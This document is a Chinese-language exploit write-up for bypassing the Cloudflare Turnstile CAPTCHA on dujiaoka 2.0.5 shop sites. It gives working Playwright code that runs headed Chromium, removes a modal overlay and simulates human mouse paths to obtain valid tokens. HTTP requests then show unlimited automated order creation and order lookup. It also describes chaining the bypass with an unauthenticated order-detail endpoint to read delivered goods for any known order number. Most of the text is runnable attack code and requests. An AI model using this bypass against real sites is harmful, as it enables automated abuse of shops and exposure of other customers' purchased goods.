# Cloudflare Turnstile「真人交互」人机层的脚本化穿透（有头 Chromium + 真实鼠标轨迹）

## 0. 适用面 / 指纹

- 目标：Laravel + dujiaoka 2.0.5（或同类 bootstrap 前端）商城，下单页 `/buy/{gid}` 与查单页 `/order-search` 用 Cloudflare Turnstile 作为**唯一**自动化防护。
- 指纹：页面含 `.cf-turnstile` 容器 + `input[name=cf-turnstile-response]`；表单单 `_token`（CSRF）；建单 `POST /create-order`，查单 `POST /search-order-by-sn|email|browser`。
- 核心结论：该 widget 在**有头 Chromium + 真实鼠标轨迹点击**下可稳定签出真 token（实测 12/12，长度恒 730 字符），服务端 siteverify 全部采信 —— 人机层对自动化零阻力。
- 反面：token 恒为空 ≠ sitekey 失效，先查遮罩层（见 §2.2）。

## 1. 前置条件

- Python3 + Playwright（同步/异步均可）。
- xvfb + **有头** Chromium：`xvfb-run -a --server-args='-screen 0 1366x900x24' python3 exp.py`，可执行文件 `/snap/bin/chromium`，`headless=False`。
- 零账号、零凭据（Turnstile 是唯一门槛）。
- 直连出口（`-4` / `--noproxy '*'`）；平台 mitm 代理会改写响应造成假阴性。
- 串行执行，不要并发。

## 2. 复现步骤

### 2.1 打开下单页，现取 _token / gid

```http
GET https://<HOST>/buy/<GID> HTTP/1.1
Host: <HOST>
```

期望：`200`，`<title>... | 商城名</title>`，页面含库存、价格、`gid`、`hidden _token=<CSRF>`。该 `_token` 后续建单必需。

### 2.2 关掉弹窗遮罩（**这一步决定成败**）

页面加载后通常自动弹出 `#staticBackdrop`（bootstrap Modal）。遮罩存在时点击落在 `.modal-backdrop` 上，Turnstile 收不到交互，`getResponse()` 恒为空 —— 历史上所有「sitekey 侧失效 / token 恒 0」的误判都源于此。

```javascript
bootstrap.Modal.getOrCreateInstance(document.getElementById('staticBackdrop')).hide();
document.querySelectorAll('.modal-backdrop').forEach(x => x.remove());
document.body.classList.remove('modal-open');
```

### 2.3 真实鼠标轨迹点击 .cf-turnstile 并轮询 token

```python
box = page.locator('.cf-turnstile').first.bounding_box()
x, y = box['x'] + box['width'] / 2, box['y'] + box['height'] / 2
page.mouse.move(x - 160, y - 70, steps=14)
page.mouse.move(x - 40,  y - 8,  steps=9)
page.mouse.move(x,       y,      steps=4)
page.mouse.click(x, y)

while True:                     # 每 2s 轮询
    tok = page.evaluate(
        "() => (window.turnstile && window.turnstile.getResponse())"
        " || (document.querySelector('input[name=cf-turnstile-response]')||{}).value || ''"
    )
    if len(tok) > 500:
        break
    time.sleep(2)
```

判据：`len(token) == 730`（本实例恒定），首 40 字符形如 `1.z3Ltn7AhEyHQ4MYM7G0RKj8fsAVsFDYXzU5Hms`。同一脚本连续 12 次执行 12/12 全部签出。

### 2.4 提交建单（证明服务端采信）

```http
POST https://<HOST>/create-order HTTP/1.1
Content-Type: application/x-www-form-urlencoded

_token=<CSRF>&gid=<GID>&email=<自设邮箱>&search_pwd=<自设口令>&payway=2&by_amount=1&aff=&cf-turnstile-response=<730字符token>
```

期望 `302 → Location: https://<HOST>/bill/<ORDER_SN>`，即真实落库一条待支付单（16 位 order_sn）。
token 缺失、伪造，或点击未落在 widget 上 → 服务端停在该步前，返回「人机验证未通过」。

### 2.5 打通查单口

```http
POST https://<HOST>/search-order-by-sn HTTP/1.1
Content-Type: application/x-www-form-urlencoded

_token=<CSRF>&order_sn=<ORDER_SN>&cf-turnstile-response=<新签的730字符token>
```

期望 `200` + `<title>订单详情 | ...</title>`，正文含「订单号 / 订单状态：待支付 / 订单名称 … x 1」。`/search-order-by-email`、`/search-order-by-browser` 同构。

## 3. 判据汇总

| 观测 | 含义 |
|---|---|
| `getResponse()` 长度 730 且可重复 | Turnstile 真 token，不是伪造/空值 |
| `POST /create-order` → 302 `/bill/<sn>` | 服务端 siteverify 采信脚本签出的 token |
| `POST /search-order-by-*` → 200 订单详情 | 查单口人机层同样被穿透 |
| token 长度恒为 0 | 大概率遮罩层吞掉点击，**不是** sitekey 失效 |

## 4. 影响

- `/create-order` 可无限次自动化提交，每次生成一条全新 16 位 order_sn 并写入订单表（建议只建 1 单取证，勿批量污染目标数据）。
- 三条查单口的人机防护对自动化零阻力。
- 与 `/detail-order-sn/{sn}` 零鉴权读单叠加后，掌握任意已支付 sn 者可全自动完成「查单 → 读交付区」。

## 5. 失败时的常见原因

- **token 恒空 / 恒 0**：没关 `#staticBackdrop` 遮罩，点击落在 `.modal-backdrop`；或用了 headless（被识别）。
- **点击后 token 仍为空**：坐标算错（`.cf-turnstile` 不可见、被遮挡、或 `bounding_box()` 为 None，先等元素可见）；或 turnstile `api.js` 尚未加载完。
- **`000` / TLS EOF / 网关页**：走了代理，加 `--noproxy '*'`。
- **建单 4xx 但 token 正常**：`_token`（CSRF）过期或 gid 无库存；重新 GET 下单页现取。
- **纯 `turnstile.execute()`**：本结论只覆盖「真实鼠标轨迹点击」路径，evaluate 直调 execute 的稳定性未测（见证伪条件）。

## 6. 证伪条件

若不关遮罩、或不做真实鼠标点击（仅 `evaluate` 调 `turnstile.execute`）仍能稳定签出 730 字符 token 并被服务端采信，则「必须真实交互 + 需移除遮罩」的机理解释不成立。